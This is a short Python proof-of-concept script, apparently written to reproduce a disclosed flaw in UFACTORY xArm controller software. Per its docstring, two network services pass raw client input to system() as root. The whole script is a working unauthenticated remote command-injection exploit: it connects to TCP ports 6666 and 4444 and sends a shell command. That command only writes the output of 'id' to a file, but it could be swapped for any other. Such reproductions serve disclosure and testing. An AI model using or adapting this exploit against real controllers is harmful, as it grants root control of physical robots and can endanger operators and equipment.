#!/usr/bin/env python3
"""XARMCTRL-F1 reproduction.

UFACTORY xArm controller runtime 2.8.2 ships UserProgramServer, whose
user_prog_thd (TCP 6666) and play_rec_p1_thd (TCP 4444) threads pass the bytes
received from a client directly to system().  This script sends one command that
writes the current identity to /tmp/poc_out.

Usage:
    python3 poc.py <controller-ip>

Expected result: the command runs with the privileges of UserProgramServer
(root on the controller), so /tmp/poc_out contains a line such as
    uid=0(root) gid=0(root) groups=0(root)

The request is non-destructive: it only creates /tmp/poc_out.
"""

import socket
import sys

COMMAND = b"id > /tmp/poc_out\n"
PORTS = (6666, 4444)


def main():
    if len(sys.argv) != 2:
        print(__doc__)
        return 1
    host = sys.argv[1]
    for port in PORTS:
        try:
            sock = socket.create_connection((host, port), timeout=5)
        except OSError as exc:
            print("[!] tcp/%d: %s" % (port, exc))
            continue
        sock.sendall(COMMAND)
        sock.shutdown(socket.SHUT_WR)
        sock.close()
        print("[+] tcp/%d: command sent" % port)
    print("[*] read /tmp/poc_out on the controller to confirm execution")
    return 0


if __name__ == "__main__":
    sys.exit(main())
